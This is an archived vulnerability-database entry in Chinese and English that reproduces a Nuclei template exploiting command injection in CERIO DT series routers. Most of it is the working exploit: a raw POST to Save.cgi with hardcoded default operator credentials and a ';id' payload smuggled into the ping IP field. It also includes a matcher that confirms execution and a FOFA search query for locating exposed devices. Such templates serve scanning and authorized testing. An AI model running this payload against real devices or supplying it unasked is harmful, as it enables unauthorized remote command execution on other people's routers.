---
title: 'cerio-dt-rce: CERIO-DT Interface - Command Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: cerio-dt-rce
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/cerio-dt-rce.yaml
biupoc_url: https://poc.biu.life/ti/U5j4u5PQpEUT-qWIbRN67uP2Unm05xS0B_iYFOmI6WbiT71P0tRF9UkIapKb6_sBCZPBi9JlFkvQgwW2jTq7RUMT80Ts5yvZ62Rt-Q
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/cerio-dt-rce.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/cerio-dt-rce.yaml
- https://github.com/hook-s3c/CVE-2018-18852
- https://github.com/projectdiscovery/nuclei-templates
- https://nvd.nist.gov/vuln/detail/CVE-2018-18852
---

# cerio-dt-rce: CERIO-DT Interface - Command Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/U5j4u5PQpEUT-qWIbRN67uP2Unm05xS0B_iYFOmI6WbiT71P0tRF9UkIapKb6_sBCZPBi9JlFkvQgwW2jTq7RUMT80Ts5yvZ62Rt-Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：cerio-dt-rce
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

CERIO DT series routers have an operation command injection vulnerability in specific versions. An attacker could exploit this vulnerability to execute commands.

## PoC

```yaml
id: cerio-dt-rce

info:
  name: CERIO-DT Interface - Command Execution
  author: pussycat0x
  severity: critical
  description: |
    CERIO DT series routers have an operation command injection vulnerability in specific versions. An attacker could exploit this vulnerability to execute commands.
  reference:
    - https://github.com/20142995/sectool
    - https://github.com/tanjiti/sec_profile
    - https://github.com/wy876/POC/blob/main/D-Link_DAR-8000%E6%93%8D%E4%BD%9C%E7%B3%BB%E7%BB%9F%E5%91%BD%E4%BB%A4%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E(CVE-2023-4542).md
  classification:
    cwe-id: CWE-78
  metadata:
    verified: true
    max-request: 1
    fofa-query: title="DT-100G-N" || title="DT-300N" || title="DT-100G" || title="AMR-3204G" || title="WMR-200N"
  tags: cerio,rce,vuln

http:
  - raw:
      - |
        POST /cgi-bin/Save.cgi?cgi=PING HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic b3BlcmF0b3I6MTIzNA==
        Content-Type: application/x-www-form-urlencoded

        pid=2061&ip=127.0.0.1;id&times=1

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "uid=([0-9(a-z)]+) gid=([0-9(a-z)]+)"

      - type: status
        status:
          - 200
# digest: 4a0a004730450221009dbb7bc95dd61af5905200c2edf8572fc31ad2a93f5a4661a755b56f1a90f5ca02203e47b13dc22629e96d3853ea9a3952a66b6468eb6be148744ed42b678040b356:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cerio-dt-rce-cerio-dt-interface-command-execution.yaml`](../../pocs/2025/2025_cerio-dt-rce-cerio-dt-interface-command-execution.yaml)


## 参考链接

- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/cerio-dt-rce.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/cerio-dt-rce.yaml
- https://github.com/hook-s3c/CVE-2018-18852
- https://github.com/projectdiscovery/nuclei-templates
- https://nvd.nist.gov/vuln/detail/CVE-2018-18852
